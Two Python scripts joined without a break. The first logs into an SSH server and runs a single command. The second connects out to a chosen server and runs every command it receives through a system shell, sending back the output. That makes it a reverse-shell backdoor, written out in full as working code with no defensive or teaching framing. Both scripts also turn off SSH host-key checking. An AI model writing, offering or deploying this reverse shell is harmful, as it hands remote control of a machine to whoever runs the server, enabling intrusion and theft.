import threading
import paramiko
import subprocess

def ssh_command(ip, port, user, passwd, command):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(ip, port=port, username=user, password=passwd)
    ssh_session = client.get_transport().open_session()
    if ssh_session.active:
        ssh_session.exec_command(command)
        print(ssh_session.recv(1024).decode('utf-8'))
    return

if __name__ == '__main__':
    target_ip = input("Enter Server IP: ")
    target_port = int(input("Enter Server Port (e.g., 2222): "))
    username = input("Enter Username: ")
    password = input("Enter Password: ")
    cmd = input("Enter Command to execute: ")

    ssh_command(target_ip, target_port, username, password, cmd)
import sys
import getpass
import paramiko
import subprocess

def ssh_command(ip, port, user, passwd):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(ip, port=port, username=user, password=passwd)
    except Exception as e:
        print(f"[-] Connection failed: {e}")
        sys.exit(1)

    ssh_session = client.get_transport().open_session()
    if ssh_session.active:
        print("[+] Handshake successful. Waiting for server commands...")
        print(ssh_session.recv(1024).decode('utf-8'))
        
        while True:
            try:
                command = ssh_session.recv(4096).decode('utf-8')
                if not command or command == 'exit':
                    break
                
                try:
                    output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
                    if not output:
                        ssh_session.send(b"Command executed with no output.")
                    else:
                        ssh_session.send(output)
                except Exception as e:
                    ssh_session.send(str(e).encode('utf-8'))
                    
            except KeyboardInterrupt:
                break
                
    client.close()

if __name__ == '__main__':
    target_ip = input("Enter Server IP: ")
    target_port = int(input("Enter Server Port (e.g., 2222): "))
    username = input("Enter Username: ")
    password = getpass.getpass("Enter Password: ")

    ssh_command(ip=target_ip, port=target_port, user=username, passwd=password)